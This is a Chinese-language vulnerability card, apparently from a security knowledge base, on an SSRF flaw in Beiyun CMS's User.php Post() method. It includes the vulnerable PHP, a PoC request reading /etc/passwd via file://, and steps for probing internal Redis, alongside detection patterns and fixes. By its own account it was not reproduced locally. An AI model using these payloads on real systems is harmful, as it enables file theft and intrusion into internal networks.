---
id: web-generic-ssrf-beiyun-cms-user-post-curl-file-scheme
title: 贝云CMS 前台 application/index/controller/User.php 的 Post($curlPost,$url) 用户可控 url 直接 curl_exec：file:// 读任意文件与内网探测 SSRF
type: scenario
domain: web
path: web/generic/ssrf
technique: beiyun-cms-user-post-curl-user-url-ssrf
tags:
- php
- beiyun
- cms
- ssrf
- curl
- file-scheme
- front-end
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: V1289
  verified_at: '2026-12-15T05:18:46+08:00'
  notes: 已对照原文代码核对：User.php Post($curlPost,$url) 的 url 直入 CURLOPT_URL+curl_exec，原文 payload 写作 postcurlPost=…（卡内按 post?curlPost 理解）；原文代码设 CURLOPT_NOBODY=true，file:// 能否回显内容未验证（原文称 file 协议可读任意文件）；未设版本；未本地复现。
url: /docs/web/generic/ssrf/web-generic-ssrf-beiyun-cms-user-post-curl-file-scheme/
draft: false
kb_aliases:
- 贝云cms SSRF
- User.php Post curl_exec
- curlPost url 可控
- file:// 任意文件读取 SSRF
---

## 一句话结论

贝云 CMS 前台 `application/index/controller/User.php` 的 `Post($curlPost,$url)` 把用户传入的 `$url` 直接交给 `curl_setopt(CURLOPT_URL)` 后 `curl_exec`，无白名单/协议限制；攻击者访问前台路由并令 `url=file:///etc/passwd` 即可读服务器任意绝对路径文件（或改 http 协议探测内网/打内网服务，如 SSRF 打 redis）。

## 原理

- **代码（application/index/controller/User.php）**：
  ```php
  public function Post($curlPost,$url){
      $curl = curl_init();
      curl_setopt($curl, CURLOPT_URL, $url);
      curl_setopt($curl, CURLOPT_HEADER, false);
      curl_setopt($curl, CURLOPT_RETURNTRANSFER, true);
      curl_setopt($curl, CURLOPT_NOBODY, true);
      curl_setopt($curl, CURLOPT_POST, true);
      curl_setopt($curl, CURLOPT_POSTFIELDS, $curlPost);
      $return_str = curl_exec($curl);
      curl_close($curl);
      return $return_str;
  }
  ```
  请求参数（`curlPost` 与 `url`）直接传给该方法，`$url` 完全可控；`CURLOPT_NOBODY=true` 只取响应头但可配合 `file://` 的返回。
- **危害**：`file:///etc/passwd` 之类绝对路径读文件（`file_get_contents` 等价，file:// 需绝对路径→需知道路径）；http 协议可探内网、攻击 redis 等（原文：“主要还是看利用环境”）。
- **原文 payload**：`index.php/index/User/post?curlPost=postdata&url=file:///etc/passwd`（原文写作 `index.php/index/User/postcurlPost=...`，应理解路由参数 `post` + 查询串 `curlPost`）。

## 触发条件

- 贝云 CMS 部署、前台 `index/index/User/post` 路由可达。
- 控制器/动作参数 `url` 与 `curlPost` 未做协议/内网白名单校验。
- 前台入口无需登录即可调用（原文称前台）。

## 利用步骤

1. 访问 `index.php/index/User/post?curlPost=postdata&url=file:///etc/passwd` 看返回。
2. 文件读取需要绝对路径（可先读 `/proc/self/environ`、`/etc/passwd` 推断路径）。
3. 改 `url=http://127.0.0.1:6379/...` 等做内网探测或攻击内网服务。

## PoC

```http
GET /index.php/index/User/post?curlPost=postdata&url=file:///etc/passwd HTTP/1.1
Host: target
```

## 变体与关联

- 同类 curl 用户可控 URL SSRF：`web/generic/ssrf` 同层多卡。
- 原文后续 XXE 例：[[web-generic-xxe-douxin-v404-wechat-notify-simplexml-php-input]]。
- 边界：curl 自身禁 `file://`（如 PHP 的 curl 未编译 file 协议）或 url 被过滤内网/协议则限制；file:// 需绝对路径。

## 检测与防御

- 修复：url 协议白名单（只 http/https）、内网 IP 黑名单/解析后校验、禁止重定向；不把用户 url 直接给 curl。
- 检测：`url` 参数出现 `file://`、`gopher://`、`dict://`、127.0.0.1、内网段；异常出网。
- 防御：出网代理/防火墙隔离。
